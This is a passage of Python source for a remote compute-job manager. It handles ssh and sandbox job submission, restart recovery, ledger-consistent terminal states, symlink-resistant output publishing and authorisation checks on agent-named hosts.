    def _host_staging_dir(self, job_id: str) -> Path:
        """A fresh, host-owned, unguessable directory to extract a harvest into.

        Under the data dir, never the workspace, and with a random suffix so a
        cell cannot pre-create it. This is where the *trusted* manifest is
        built — the workspace copy is only for `save_artifact` reachability.
        """
        name = harvest_dir_name(job_id)
        return Path(tempfile.mkdtemp(prefix=f"{name}-", dir=str(self._hpc_stage_root)))

    def _publish_harvest(self, staging: Path, dest: Path) -> None:
        """Replace the workspace harvest dir wholesale with the verified tree.

        The manifest was already built from ``staging`` (host-owned), so this
        move is only about making the files reachable to ``save_artifact``.

        Symlink-resistant. `_safe_harvest_dest` validated the path *earlier*, but
        the `hpc` parent is in the kernel-writable workspace, so a cell can swap
        it for a symlink afterwards — and a plain `os.replace`/`copytree` would
        follow it, moving the trusted tree outside the sandbox. The `hpc` root is
        opened once with `O_NOFOLLOW | O_DIRECTORY` (refusing a symlinked root),
        and *every* subsequent step — the removal of a stale entry, the rename,
        and the cross-device copy — is anchored to that directory fd. Nothing
        re-resolves the `hpc` pathname, so the parent cannot be substituted after
        the check to redirect a removal or write outside the opened directory.
        """
        self.has_published = True
        try:
            root_fd = os.open(
                self._hpc_root, os.O_RDONLY | os.O_DIRECTORY | os.O_NOFOLLOW
            )
        except OSError as e:
            raise ComputeError(
                f"the hpc root is not a real directory ({e}); refusing to "
                f"publish the harvest through it",
                "unsafe_archive",
            )
        try:
            name = dest.name
            # What is there now, possibly planted by a cell. It goes fd-relatively,
            # so a swapped `hpc` pathname cannot redirect the recursive removal
            # outside the opened root, and a link goes without what it points at.
            _rmtree_at(root_fd, name)
            announce = getattr(_ANNOUNCING, "announce", None)
            if announce is not None:
                announce(Path(staging), name)
            try:
                os.rename(str(staging), name, dst_dir_fd=root_fd)
            except OSError as move_err:
                if getattr(move_err, "errno", None) != errno.EXDEV:
                    raise
                # Cross-device. Copying takes as long as the files are large, and
                # makes other files of them. Under a name with a dot no run lists
                # them, half of one or whole. So copy beside the entry, announce the
                # copies, and only then give the folder its name. Again anchored to
                # the fd, never the `hpc` pathname, and never following a symlink
                # from the staging tree.
                arriving = f".{name}.arriving"
                _rmtree_at(root_fd, arriving)
                try:
                    _copytree_at(Path(staging), root_fd, arriving)
                    if announce is not None:
                        announce(self._hpc_root / arriving, name)
                    os.rename(arriving, name, src_dir_fd=root_fd, dst_dir_fd=root_fd)
                except BaseException:
                    with suppress(OSError):
                        _rmtree_at(root_fd, arriving)
                    raise
                shutil.rmtree(staging, ignore_errors=True)
        finally:
            os.close(root_fd)

    # --- durability -------------------------------------------------------
    def _rehydrate(self) -> None:
        """Load *this session's* jobs that may still be live remotely.

        Without this a restart stranded every in-flight job: the ssh process
        kept running under nohup and the byoc sandbox kept billing, while
        `result()` answered "no such job" and `_live_count()` reset to zero —
        so the session would happily oversubscribe a provider that was still
        busy with work it had forgotten.

        Scoped to ``owner_key``: an unscoped load handed every installation-wide
        live row to whichever session built a manager first, so a poll would
        then publish another session's harvested outputs into *this* session's
        workspace. Recovery must only adopt the jobs this session submitted.
        """
        if self._store is None:
            return
        try:
            recovered = self._store.live_compute_jobs(
                owner_key=self._owner_key, scoped=True
            )
        except Exception:  # noqa: BLE001 - a broken record must not stop startup
            return
        for record in recovered:
            try:
                self._jobs[record["job_id"]] = self._from_record(record)
            except Exception:  # noqa: BLE001 - one bad row must not stop the rest
                continue

    @staticmethod
    def _from_record(record: dict) -> dict:
        job = {
            "job_id": record["job_id"],
            "provider": record["provider"],
            "status": record.get("status") or "running",
            "outputs": record.get("outputs"),
            "input_versions": list(record.get("input_versions") or []),
            "idempotency_key": record.get("idempotency_key"),
            "receipt": record.get("receipt"),
            "termination_reason": record.get("termination_reason"),
            "reason": record.get("reason"),
            "submitted_at": record.get("submitted_at"),
            "recovered": True,
        }
        for key in ("alias", "workdir", "pid", "pgid", "sandbox_id"):
            if record.get(key):
                job[key] = record[key]
        family, _, alias = str(record["provider"]).partition(":")
        if family == "ssh":
            # Nobody wrote these down if the submit was not answered.
            job.setdefault("alias", alias)
            job.setdefault("workdir", _ssh_job_dir(record["job_id"]))
        return job

    def adopt_record(self, record: dict) -> bool:
        """Load one of this owner's live rows when rehydrate did not.

        A restart builds a fresh map from live rows only. A row that failed to
        load, or whose owner path spelling differs from the one the map was
        built with, is still this session's job: adopting it lets ``result``
        poll it. Another owner's row is refused. A terminal row is refused too
        — putting one in the map would let a later poll treat a finished job
        as a live handle.
        """
        job_id = str(record.get("job_id") or "")
        if not job_id or not states.is_live(record.get("status")):
            return False
        if not self._same_owner(record.get("owner_key")):
            return False
        try:
            job = self._from_record(record)
        except Exception:  # noqa: BLE001 - one bad row must not become a handle
            return False
        with self._lock:
            self._jobs.setdefault(job_id, job)
        return True

    def _same_owner(self, recorded: Any) -> bool:
        """True when ``recorded`` is this manager's workspace, either spelling."""
        if self._owner_key is None:
            return recorded in (None, "")
        if recorded == self._owner_key:
            return True
        if not isinstance(recorded, str) or not recorded:
            return False
        try:
            return os.path.realpath(recorded) == os.path.realpath(self._owner_key)
        except OSError:
            return False

    def _persist(self, job_id: str, **fields: Any) -> None:
        """Non-terminal bookkeeping. Never used for an end state — see
        :meth:`_commit_terminal`, which must not swallow anything."""
        if self._store is None:
            return
        try:
            self._store.update_compute_job(job_id, **fields)
        except Exception:  # noqa: BLE001 - never fail an op on bookkeeping
            pass

    def _note_live(self, job: dict, reason: str) -> None:
        """Write ``reason`` on a job that is still live, and on no other.

        `_persist` is an unconditional UPDATE, so a note about a stop or a
        transfer that failed could land on a row that another request had just
        ended, and a finished job would claim that it "may still be running".
        Naming the live status makes the ledger refuse the note instead.

        A job that waits for its files keeps saying so, whatever a later stop
        has to report: the next one reads it back (see `_settle`). And that its
        sandbox is out of reach tells more than that a stop was not confirmed.
        It also tells more than why the files did not come the last time.
        """
        row = self._recorded(job)
        if not states.is_live(row.get("status")):
            return
        if self._files_pending(row) and not reason.startswith(_HARVEST_PENDING):
            if not self._out_of_reach({"reason": reason}):
                return
            reason = _HARVEST_PENDING + reason
        by_a_stop = reason.startswith(
            (_CANCEL_UNCONFIRMED, _CLOSE_UNCONFIRMED, _HELD_BACK, _ANOTHER_REQUEST)
        )
        if by_a_stop and self._out_of_reach(row):
            return
        if _SANDBOX_STOPPED in reason and reason != row.get("reason"):
            # Another note may take the place of this one, see `_place`.
            self._event(job["job_id"], "sandbox_stopped", {"note": reason})
        job["reason"] = reason
        self._persist(job["job_id"], status=row["status"], reason=reason)

    def _note_no_process(self, job: dict, *, found: bool) -> None:
        """Say on a live ssh job that its process is gone, or take that back.

        One host name can stand for several login nodes, and each poll reaches
        one of them. So the process can be missing today and there tomorrow,
        which is one more reason why a poll must not call the job failed.

        Two rows keep what they say. After a stop that was not confirmed, that
        something may still be running is the more careful of the two, and the
        next stop settles it. A row that does not say running has no submit on
        record that went through, and its reason tells why.

        The host has answered either way, so a note that it did not goes too.
        """
        row = self._recorded(job)
        reason = str(row.get("reason") or "")
        if found:
            if reason.startswith((_NO_PROCESS, _NOT_ASKED, _OTHER_MACHINE)):
                self._note_live(job, "")
        elif row.get("status") == states.RUNNING and not reason.startswith(
            (_CANCEL_UNCONFIRMED, _CLOSE_UNCONFIRMED)
        ):
            self._note_live(job, f"{_NO_PROCESS}{job['workdir']}")

    @staticmethod
    def _other_machine(job: dict, name: str) -> str:
        """What the record of an ssh job says when another machine was asked.

        ``name`` is the job's own machine, as the host gave it. The job can write what
        it likes there, so only something that can be a name is repeated.
        """
        known = f" ({name})" if re.fullmatch(r"[A-Za-z0-9._-]{1,64}", name) else ""
        return f"{_OTHER_MACHINE}{_ssh_own_dir(job['workdir'])}/machine{known}"

    def _confirm_started(self, job: dict, numbers: list[str]) -> None:
        """Put a job on record as running that a poll has found, but no submit confirmed.

        The numbers are the ones that a submit writes down. A job that is over by now has
        left them on the host as well, and its record then says what is known of it.
        """
        pid, pgid = (*numbers, "", "")[:2]
        status = self._recorded(job).get("status")
        if job.get("pid") or not pid.isdigit() or self._being_submitted(job):
            return
        if status not in (states.STAGING, states.UNKNOWN):
            return
        now = {
            "status": states.RUNNING,
            "alias": job["alias"],
            "workdir": job["workdir"],
            "pid": pid,
            "pgid": pgid if pgid.isdigit() and int(pgid) > 1 else None,
            "receipt": pid,
            "submitted_at": _now_ms(),
            "reason": "",
            "termination_reason": None,
        }
        if self._checked_update(job["job_id"], **now) and self._still_live(job):
            job.update(now)
            self._event(job["job_id"], "submit_confirmed", {"pid": pid})

    def _not_asked(self, job: dict, reason: str) -> dict:
        """The answer to a poll that the host did not answer.

        The live row says so as well, unless it says something already. Any other
        note tells more, and still holds: what an earlier poll found out, or that
        a stop was not confirmed.
        """
        noted = str(self._recorded(job).get("reason") or "")
        if not noted or noted.startswith(_NOT_ASKED):
            self._note_live(job, f"{_NOT_ASKED}ssh {job['alias']} echo ok")
        return {**self._ssh_unknown(job, reason), "host_answered": False}

    @staticmethod
    def _files_pending(row: dict) -> bool:
        """Whether a job is over and an attempt to collect its files failed."""
        return str(row.get("reason") or "").startswith(_HARVEST_PENDING)

    @staticmethod
    def _out_of_reach(row: dict) -> bool:
        """Whether nobody could ask about a job when that was last tried."""
        reason = str(row.get("reason") or "").removeprefix(_HARVEST_PENDING)
        return reason.startswith(tuple(_OUT_OF_REACH.values()))

    def _recorded(self, job: dict) -> dict:
        """The job as the ledger has it, or as this manager does without one."""
        if self._store is None:
            return job
        try:
            return self._store.get_compute_job(job["job_id"]) or job
        except Exception:  # noqa: BLE001 - bookkeeping must not mask the caller's error
            return job

    def _still_live(self, job: dict) -> bool:
        """Whether the job is live on record too, once memory has caught up.

        A person's cancel or refresh runs on a manager of its own, so the job it
        ended went on holding a slot here, and could be cancelled once more.
        """
        if states.is_live(job.get("status")):
            row = self._recorded(job)
            if row.get("sandbox_id") and not job.get("sandbox_id"):
                # This manager was built before the submit was through.
                job["sandbox_id"] = row["sandbox_id"]
            if states.is_terminal(row.get("status")):
                job["status"] = row["status"]
                if row.get("exit_code") is not None:
                    job["exit_code"] = row["exit_code"]
                # Only this manager knows what it had reserved for the job.
                self._finish_resource(job["job_id"], terminal_at=row.get("terminal_at"))
        return states.is_live(job.get("status"))

    def _checked_update(self, job_id: str, **fields: Any) -> bool:
        """Update a job row *without* swallowing a storage failure into a false
        success. Returns whether the write landed. An ``IllegalTransition``
        counts as landed — the row is already in a stronger, definite state
        than the one asked for.
        """
        if self._store is None:
            return True
        try:
            updated = self._store.update_compute_job(job_id, **fields)
        except states.IllegalTransition:
            return True
        except Exception:  # noqa: BLE001 - a swallowed durable write is the bug
            return False
        # A ``None`` return means no row matched: ``_claim`` degraded to
        # in-memory on a transient DB error and never created the row, so there
        # is nothing to update. The receipt did *not* land — reporting it as
        # landed let submit return a clean ``running`` over a job with no durable
        # row, unrecoverable after a restart. Treat it as a failed write so the
        # submit paths fall back to the indeterminate, reconcilable state.
        return updated is not None

    def _persist_terminal(self, job_id: str, **fields: Any) -> bool:
        """Write a terminal state for a job that has no in-memory row yet.

        Returns whether the durable write actually landed. Unlike ``_persist``
        it does not swallow a storage failure into a false success: the submit
        paths that use it fall back to an indeterminate, reconcilable state
        when it returns ``False``, rather than reporting a rejection the ledger
        never recorded.
        """
        return self._checked_update(job_id, **fields)

    def _persist_receipt(self, job_id: str, **fields: Any) -> bool:
        """Non-swallowing write of a submit-*success* receipt — the RUNNING
        transition that records the sandbox_id / remote pid.

        That receipt is the only durable handle able to name a now-billing
        resource after a restart. Writing it through the swallow-everything
        ``_persist`` *after* the in-memory write let a dropped write (SQLite
        BUSY, disk full) report a clean ``running`` over a row still at
        ``staging`` with no receipt — an orphan that bills forever with nothing
        able to name it. The submit paths degrade to an indeterminate,
        reconcilable state when this returns ``False``.
        """
        return self._checked_update(job_id, **fields)

    def _degrade_submit_to_indeterminate(
        self,
        job_id: str,
        *,
        provider: str,
        reason: str,
        sandbox_id: str | None = None,
        alias: str | None = None,
        workdir: str | None = None,
        pid: str | None = None,
        pgid: str | None = None,
        extra_return: dict | None = None,
    ) -> dict:
        """A submit whose remote op succeeded but whose durable receipt could
        not be written. The resource is live and billing; keep it nameable and
        reconcilable exactly as :meth:`_fail_submit` does for an indeterminate
        submit — never report a clean ``running`` the ledger never recorded.
        """
        fields: dict[str, Any] = {"reason": reason, "submitted_at": _now_ms()}
        receipt = sandbox_id or pid
        if sandbox_id:
            fields["sandbox_id"] = sandbox_id
        if alias:
            fields["alias"] = alias
        if workdir:
            fields["workdir"] = workdir
        if pid:
            fields["pid"] = pid
            fields["pgid"] = pgid
        if receipt:
            fields["receipt"] = receipt
        self._persist(
            job_id,
            status=states.UNKNOWN,
            termination_reason=states.REASON_SUBMIT_INDETERMINATE,
            **fields,
        )
        self._track_live(
            job_id,
            provider,
            states.UNKNOWN,
            sandbox_id=sandbox_id,
            alias=alias,
            workdir=workdir,
            pid=pid,
            pgid=pgid,
            receipt=receipt,
            termination_reason=states.REASON_SUBMIT_INDETERMINATE,
            reason=reason,
            submitted_at=fields["submitted_at"],
        )
        self._event(
            job_id,
            "submit_indeterminate",
            {"reason": reason, "sandbox_id": sandbox_id, "pid": pid},
        )
        out = {
            "job_id": job_id,
            "status": states.UNKNOWN,
            "reason": reason,
            "concurrency": {"live": self._live_count(), "limit": self._limit},
        }
        if extra_return:
            out.update(extra_return)
        return out

    def _commit_terminal(
        self,
        job: dict,
        status: str,
        *,
        event: str | None = None,
        event_payload: dict | None = None,
        **fields: Any,
    ) -> dict | None:
        """Write an end state to the ledger *before* anything else believes it.

        Returns ``None`` when the write landed, and the row that actually won
        when the compare-and-swap lost — having first re-synced the in-memory
        job to it. The caller must report *that* state.

        The repository's compare-and-swap was already correct. What was not:
        every caller here set ``job["status"]`` first and then handed the write
        to ``_persist``, which swallows exceptions. A cancel racing a result
        therefore left SQLite at ``succeeded`` while memory *and the answer
        returned to the caller* said ``cancelled``. Nothing downstream could
        detect the disagreement, because both halves were confident.

        So the order is inverted and the exception is not swallowed:

          * persist first — a status nothing durable holds is not a status;
          * only then update memory and emit the event, so an observer never
            sees a terminal state the ledger has not accepted;
          * a lost compare-and-swap re-reads the row and reports the conflict;
          * any *other* persistence failure propagates. A terminal state we
            could not record is a fact the caller has to hear: the row stays
            live and ``reconcile`` will keep surfacing it, which is the safe
            direction, but claiming success over a failed write is not.
        """
        job_id = job["job_id"]
        if self._store is None:
            job["status"] = status
            self._finish_resource(job_id)
            if event:
                self._event(job_id, event, event_payload)
            return None
        try:
            self._store.update_compute_job(job_id, status=status, **fields)
        except states.IllegalTransition:
            row = self._store.get_compute_job(job_id) or {}
            actual = row.get("status") or status
            job["status"] = actual
            if row.get("exit_code") is not None:
                job["exit_code"] = row["exit_code"]
            self._event(
                job_id,
                "terminal_conflict",
                {"requested": status, "actual": actual},
            )
            if states.is_terminal(actual):
                self._finish_resource(job_id, terminal_at=row.get("terminal_at"))
            return row or {"job_id": job_id, "status": actual}
        job["status"] = status
        self._finish_resource(job_id, terminal_at=fields.get("terminal_at"))
        if event:
            self._event(job_id, event, event_payload)
        return None

    @staticmethod
    def _terminal_conflict_result(
        job: dict,
        requested: str,
        row: dict,
        output_files: list[str],
        artifact_manifest: list[dict] | None = None,
    ) -> dict:
        """A poll that harvested real files onto a job that had already ended.

        The harvest is kept — the bytes are on disk and throwing them away
        helps nobody — but the *verdict* is the one the ledger holds, not the
        one this poll computed.
        """
        return {
            "status": row.get("status"),
            "job_id": job["job_id"],
            "exit_code": row.get("exit_code"),
            "output_files": output_files,
            "artifact_manifest": list(artifact_manifest or []),
            "conflict": {"requested": requested, "actual": row.get("status")},
            "hint": (
                "this job reached a terminal state before the poll completed; "
                "the recorded outcome is authoritative and was not overwritten"
            ),
        }

    def _event(self, job_id: str, kind: str, payload: dict | None = None) -> None:
        if self._store is None:
            return
        try:
            self._store.append_compute_job_event(job_id, kind, payload)
        except Exception:  # noqa: BLE001
            pass

    def _track_live(
        self, job_id: str, provider: str, status: str, **fields: Any
    ) -> None:
        """Keep a live-but-unresolved job in the in-process view too.

        ``_live_count`` reads ``self._jobs``, and only a *successful* submit
        ever wrote there — so an indeterminate submit occupied no concurrency
        slot until a restart happened to rehydrate it from the database. That
        is backwards: a job whose fate is unknown is exactly the one that may
        be consuming the provider's capacity, and the session would cheerfully
        oversubscribe on top of it.
        """
        with self._lock:
            job = self._jobs.setdefault(
                job_id, {"job_id": job_id, "provider": provider}
            )
            job["status"] = status
            job.update({k: v for k, v in fields.items() if v})

    def _fail_submit(
        self,
        job_id: str,
        exc: BaseException,
        *,
        provider: str,
        sandbox_id: str | None = None,
        workdir: str | None = None,
        nothing_left: bool = False,
    ) -> None:
        """Give a submit that raised an honest terminal state, never `staging`.

        The distinction that matters is not failed-vs-succeeded but *definitely
        nothing happened* vs *something may be running out there*. Only the
        second costs money and needs reconciling, so anything short of an
        explicit provider rejection is recorded as ``unknown``:

        - the host deadline fired and we killed the helper mid-call, so the
          remote op may have landed after we stopped listening;
        - the helper died without writing a reply, same reasoning;
        - a sandbox was already created, which is a live billable resource
          regardless of why the later step failed.

        The sandbox id is persisted here for exactly that last case. Until now
        it lived only in the in-memory ``_sandboxes`` map, so a create that
        succeeded followed by a submit that failed left a sandbox nobody could
        name after a restart.

        The rejection test reads ``exc.indeterminate``, never the error *kind*.
        Kind answers "what went wrong"; only the raiser knows whether anything
        may nonetheless be running. Inferring from kind meant every
        ``transient`` was treated as a definite refusal — including the helper
        dying before it could write a reply, which is the single case most
        likely to have left work behind.

        ``nothing_left`` is for a caller that knows better: it was told that the
        sandbox has ended.
        """
        kind = getattr(exc, "error_kind", None)
        sandbox_id = sandbox_id or getattr(exc, "sandbox_id", None)
        rejected = nothing_left or (
            isinstance(exc, ComputeError)
            and not getattr(exc, "indeterminate", True)
            and not sandbox_id
        )
        fields: dict[str, Any] = {"reason": str(exc)}
        if sandbox_id:
            fields["sandbox_id"] = sandbox_id
            fields["receipt"] = sandbox_id
        # A rejection is only durably a rejection if the terminal write lands.
        # `_persist` swallows every storage error, so a locked or full SQLite
        # let submit report a definite `failed` while the durable claim stayed
        # `staging` — rehydrated as a live job on restart. If the terminal write
        # cannot be made, this is no longer a clean rejection: fall through to
        # the indeterminate path, which keeps the job live and reconcilable.
        if rejected and self._persist_terminal(
            job_id,
            status=states.FAILED,
            terminal_at=_now_ms(),
            termination_reason=states.REASON_SUBMIT_REJECTED,
            **fields,
        ):
            self._release_resource(job_id)
            self._event(job_id, "submit_rejected", {"error": str(exc), "kind": kind})
            if sandbox_id:
                # A container that stopped is still there. `close` removes the
                # ones that this manager's jobs name.
                self._track_live(job_id, provider, states.FAILED, sandbox_id=sandbox_id)
        else:
            self._persist(
                job_id,
                status=states.UNKNOWN,
                termination_reason=states.REASON_SUBMIT_INDETERMINATE,
                **fields,
            )
            self._track_live(
                job_id,
                provider,
                states.UNKNOWN,
                sandbox_id=sandbox_id,
                workdir=workdir,
                termination_reason=states.REASON_SUBMIT_INDETERMINATE,
                reason=str(exc),
            )
            self._event(
                job_id,
                "submit_indeterminate",
                {"error": str(exc), "kind": kind, "sandbox_id": sandbox_id},
            )

    def _refuse_if_full(self) -> None:
        with self._lock:
            # Counted without a limit too: that is when the reservation of a job
            # that somebody else ended is given back.
            live = self._live_count()
            if self._limit is not None and live >= self._limit:
                raise ComputeError(
                    "session concurrency limit reached",
                    "session_concurrency_full",
                    {"live": live, "limit": self._limit},
                )

    def _refuse_duplicate(self, idempotency_key: str | None) -> None:
        if self._store is None or not idempotency_key:
            return
        existing = self._store.compute_job_by_idempotency_key(
            idempotency_key, self._owner_key
        )
        if existing is not None:
            raise self._duplicate(idempotency_key, existing)

    @staticmethod
    def _duplicate(idempotency_key: str, first: dict) -> ComputeError:
        """The refusal of a second submit under one key, which names the ``first``."""
        way_out = "reconcile it instead of submitting again"
        # Of these there is nothing to reconcile, or not for long, and what they say
        # themselves is to submit the job again.
        if first.get("termination_reason") == states.REASON_SUBMIT_REJECTED:
            way_out = "it was never started, so submit this one under another key"
        elif first.get("status") == states.CANCELLED:
            way_out = "it was cancelled, so submit this one under another key"
        elif first.get("termination_reason") == states.REASON_NO_EXIT_CODE:
            way_out = (
                "how it ended will never be known, so look at what it left, if anything, "
                "then submit this one under another key"
            )
        elif first.get("termination_reason") == states.REASON_SUBMIT_INDETERMINATE:
            way_out = (
                "it may have started, so call .result() on it first; if that says to "
                "submit it again, submit this one under another key"
            )
        return ComputeError(
            f"a job for idempotency key {idempotency_key!r} already exists "
            f"({first['job_id']}, status {first.get('status')!r}); {way_out}",
            "duplicate_request",
        )

    def _claim(
        self,
        provider: str,
        idempotency_key: str | None,
        outputs: Any,
        input_versions: list[str] | None = None,
    ) -> str:
        """Reserve a job row *before* the submit is attempted.

        The ordering is the whole point. A row written only after a successful
        submit would be missing for exactly the case that matters: the provider
        accepted the work and the response never came back. Reserving first
        means a crash anywhere in the submit path still leaves something to
        reconcile against, rather than an orphan that bills forever.
        """
        job_id = "job-" + uuid.uuid4().hex[:12]
        # Before anybody can read the row, which does not say where the job is.
        _SENT_TO[job_id] = ""
        if self._store is None:
            return job_id
        self._refuse_duplicate(idempotency_key)
        try:
            self._store.create_compute_job(
                job_id=job_id,
                provider=provider,
                status=states.STAGING,
                idempotency_key=idempotency_key,
                outputs=outputs,
                input_versions=input_versions or None,
                owner_key=self._owner_key,
                # Never written later: a sandbox job without one is from before.
                workdir=(
                    _sandbox_workdir(job_id) if provider.startswith("byoc:") else None
                ),
            )
        except sqlite3.IntegrityError as exc:
            # The serial pre-check above cannot see a same-key row a concurrent
            # submitter has not committed yet; two callers both read None, then
            # both INSERT, and the UNIQUE idempotency index is the only thing
            # that stops the second billable remote run. Swallowing this raced a
            # duplicate job with no durable row (unrecoverable after restart).
            # A UNIQUE violation must REFUSE, naming the winner — not degrade.
            if idempotency_key:
                # Scoped: the raced winner under a per-owner index is by
                # construction this owner's own row, and naming another owner's
                # job here would reintroduce the leak the scoping closed.
                winner = self._store.compute_job_by_idempotency_key(
                    idempotency_key, self._owner_key
                )
                if winner is not None:
                    raise self._duplicate(idempotency_key, winner) from exc
            # An integrity error with no idempotency key means a genuine
            # constraint bug (e.g. a job_id collision), not a race to paper
            # over — surface it rather than run unrecorded.
            raise
        except Exception:  # noqa: BLE001 - a transient/operational DB failure
            # (BUSY, disk) is not a duplicate; degrade to in-memory rather than
            # refuse. reconcile() cannot see this job, but the run still
            # completes and reports instead of being denied outright.
            pass
        # Asked with the row in place. A deletion of the session first stops all that
        # could submit in there and then reads the rows, so it sees this one, or this
        # sees the stop. Nothing has been sent yet.
        if self._turn_stopped():
            self._discard_claim(job_id, _STOPPED_FIRST, states.REASON_SUBMIT_REJECTED)
            raise ComputeError(_STOPPED_FIRST, indeterminate=False)
        return job_id

    def reconcile(self, kw: dict | None = None) -> dict:
        """Report jobs that were live when the daemon last stopped.

        Deliberately does NOT resubmit anything. A job in `submitted` may or
        may not be running remotely, and guessing wrong costs either a
        duplicate charge or a lost result. The honest move is to surface each
        one with its receipt and let a poll — or a human — resolve it.
        """
        recovered = [job for job in self._jobs.values() if job.get("recovered")]
        entries = []
        for job in recovered:
            # A submit whose outcome was never established is the row that
            # actually costs money: the provider may have taken the work, and
            # nothing here can name what it created. Say so, rather than
            # offering the same "poll it" hint as an ordinary running job.
            indeterminate = job.get("termination_reason") in (
                states.REASON_SUBMIT_INDETERMINATE,
            )
            entry = {
                "job_id": job["job_id"],
                "provider": job["provider"],
                "status": job.get("status"),
                "receipt": job.get("receipt"),
                "hint": (
                    "poll with .result() to resolve; it may have finished "
                    "while the daemon was down"
                ),
            }
            if job.get("workdir"):
                entry["remote_workdir"] = job["workdir"]
            if job.get("sandbox_id"):
                entry["sandbox_id"] = job["sandbox_id"]
            if indeterminate:
                entry["orphan_risk"] = True
                entry["reason"] = job.get("reason")
                entry["hint"] = (
                    "this submit's outcome was never established — the "
                    "provider may have accepted the work. Inspect the receipt "
                    "or workdir before resubmitting; it is not retried "
                    "automatically because guessing wrong costs either a "
                    "duplicate charge or a lost result"
                )
            entries.append(entry)
        return {
            "recovered": entries,
            "count": len(entries),
            "orphan_risk_count": sum(1 for e in entries if e.get("orphan_risk")),
        }

    def job_history(self, kw: dict) -> dict:
        """The append-only event stream for one job, for its owner only.

        `result` and `cancel` both resolve through `self._jobs`, which
        `_rehydrate` populates owner-scoped -- so they answer only about jobs
        this session submitted. This method reached past that into the store
        with a caller-supplied id and no test at all, which made the event
        stream of *any* job on the installation readable from *any* session:
        submitted command, remote host, phases, failure reasons, harvest
        manifests.

        Same predicate as its siblings, so a job id that is not ours is
        indistinguishable from one that does not exist.
        """
        job_id = kw["job_id"]
        with self._lock:
            known = job_id in self._jobs
        if not known:
            raise ComputeError(f"no such job {job_id!r}", "not_found")
        if self._store is None:
            return {"job_id": job_id, "events": []}
        return {
            "job_id": job_id,
            "events": self._store.compute_job_events(job_id),
        }

    def confinement_status(self) -> dict:
        """Machine-readable posture for the UI/status surface.

        The description itself lives in ``security.byoc_confinement`` so that
        every surface answers from the same self-test. `doctor` had its own
        opinion and contradicted this one.

        Never silent about a degradation: a user must not read "the helper ran"
        as "the helper was confined".
        """
        from openai4s.security import byoc_confinement

        status = byoc_confinement.posture(self._confinement_mode)
        if status["state"] == "disabled":
            status["detail"] = f"{_CONFINEMENT_ENV}=off: " + status["detail"]
        elif status["state"] == "unavailable":
            status["detail"] += (
                f". Remote compute remains a Prototype capability on this "
                f"host. Set {_CONFINEMENT_ENV}=enforce to refuse byoc ops "
                f"rather than run unconfined."
            )
        return status

    def _confinement_gate(self, pid: str) -> None:
        """Fail closed when the caller demanded a boundary we cannot establish.

        The helper ships a confinement probe (`expect_confined`) and an exit
        code for failing it; the host now supplies the boundary that probe
        looks for, where one exists. Where none does — see
        ``security/byoc_confinement`` for why Linux is an open decision rather
        than an omission — `enforce` refuses the op outright, because passing
        `expect_confined=1` into an unconfined helper would only make it kill
        itself with exit 71 while proving nothing.
        """
        if self._confinement_mode != "enforce":
            return
        from openai4s.security import byoc_confinement

        can_confine, reason = byoc_confinement.available()
        if not can_confine:
            raise ComputeError(
                f"byoc provider {pid!r} refused: {_CONFINEMENT_ENV}=enforce "
                f"requires verified helper confinement, which this host cannot "
                f"establish ({reason}). Fix the deployment or set "
                f"{_CONFINEMENT_ENV}=auto to accept unconfined execution.",
                "confinement_unavailable",
            )

    # --- discovery / capability ------------------------------------------
    def has_any_provider(self) -> bool:
        return bool(self._providers) or self._has_ssh_skill()

    def _has_ssh_skill(self) -> bool:
        """The ssh:* family is enabled by the remote-compute-ssh skill being
        installed (it ships the worked example + gate), not merely by the user
        happening to have an ~/.ssh/config."""
        return (Path(self.cfg.skills_dir) / "remote-compute-ssh").is_dir()

    def provider_caps(self) -> dict:
        return {
            f"byoc:{pid}": p["meta"].get("max_concurrent")
            for pid, p in self._providers.items()
        }

    @staticmethod
    def _resolve_install_id(data_dir: Any) -> str:
        """A stable per-install id used as the byoc sandbox owner tag. Persist
        it under the data dir so reconcile can find sandboxes across runs.

        Until this took ``data_dir``, the file was always
        ``~/.openai4s/install-id``. A custom ``OPENAI4S_DATA_DIR`` kept its id
        outside its data dir, a container whose data dir is the volume minted a
        new id on every restart, and every test and capture script read or
        created the developer's real one. An id already stored there is copied
        into the data dir on first use, so existing installs keep their
        sandboxes. The legacy file stays: an older build, or another data dir
        on the same machine, may still read it.
        """
        env = os.environ.get("OPENAI4S_INSTALL_ID")
        if env:
            return env
        path = Path(data_dir) / _INSTALL_ID_FILE
        try:
            current = _read_install_id(path)
        except OSError:
            # An unreadable id may still own remote work. Do not overwrite it
            # merely because this process cannot inspect its contents.
            return uuid.uuid4().hex
        if current:
            return current
        legacy = _legacy_install_id_path()
        try:
            inherited = _read_install_id(legacy) if legacy != path else None
        except OSError:
            inherited = None
        return _publish_install_id(path, inherited or uuid.uuid4().hex)

    # --- provider family routing -----------------------------------------
    def _split(self, provider: str) -> tuple[str, str]:
        fam, _, rest = provider.partition(":")
        if fam not in ("byoc", "ssh") or not rest:
            raise ComputeError(
                f"unknown provider target {provider!r}; expected "
                f"'byoc:<id>' or 'ssh:<alias>'",
                "invalid_request",
            )
        if fam == "ssh":
            rest = _safe_alias(rest)
        return fam, rest

    def _named_destination(self, alias: str) -> str:
        """A destination an *agent* just named, or a refusal.

        Two checks, and they answer different questions. `_safe_alias` is shape:
        the name cannot be read as an option or a second word.
        `registry.is_known_alias` is authorisation: the user has actually
        offered this host, through the registry or their own `~/.ssh/config`.

        The second had exactly one call site in the whole tree -- on the submit
        path, in `host_dispatch` -- so `compute_ssh` and `compute_scp` dialled
        whatever string an agent put after `ssh:`, and neither is in
        `GATEABLE_TOOLS`, so no approval stood in front of them either.
        `523cab6` closed submit and is worded as though it closed the surface;
        it closed one of three doors.

        Only for aliases that arrive with the call. An alias read back out of a
        job record was authorised when the job was written, and re-checking it
        would mean that de-registering a host strands every job already running
        on it -- `cancel` could no longer reach the process it exists to stop.
        Those paths get `_ssh_argv`/`_scp_argv`, which keep the shape guard.
        """
        safe = _safe_alias(alias)
        if not registry.is_known_alias(safe, Path(self.cfg.data_dir)):
            raise ComputeError(
                f"ssh alias {safe!r} is not registered with this daemon; add it "
                "in Settings → Compute or to your ~/.ssh/config before an "
                "agent can reach it",
                "unknown_alias",
            )
        return safe

    def _ssh_argv(self, alias: str, *rest: str) -> list[str]:
        """`ssh <destination> <args...>`, shape-checked.

        Every ssh argv in this module is built here, so the guarantee is
        structural rather than remembered at nine call sites -- which is what
        `_split`'s comment claimed and `scp` disproved.
        """
        return ["ssh", _safe_alias(alias), *rest]

    def _scp_argv(
        self, alias: str, *, remote: str, local: str, upload: bool
    ) -> list[str]:
        """`scp` in either direction, shape-checked.

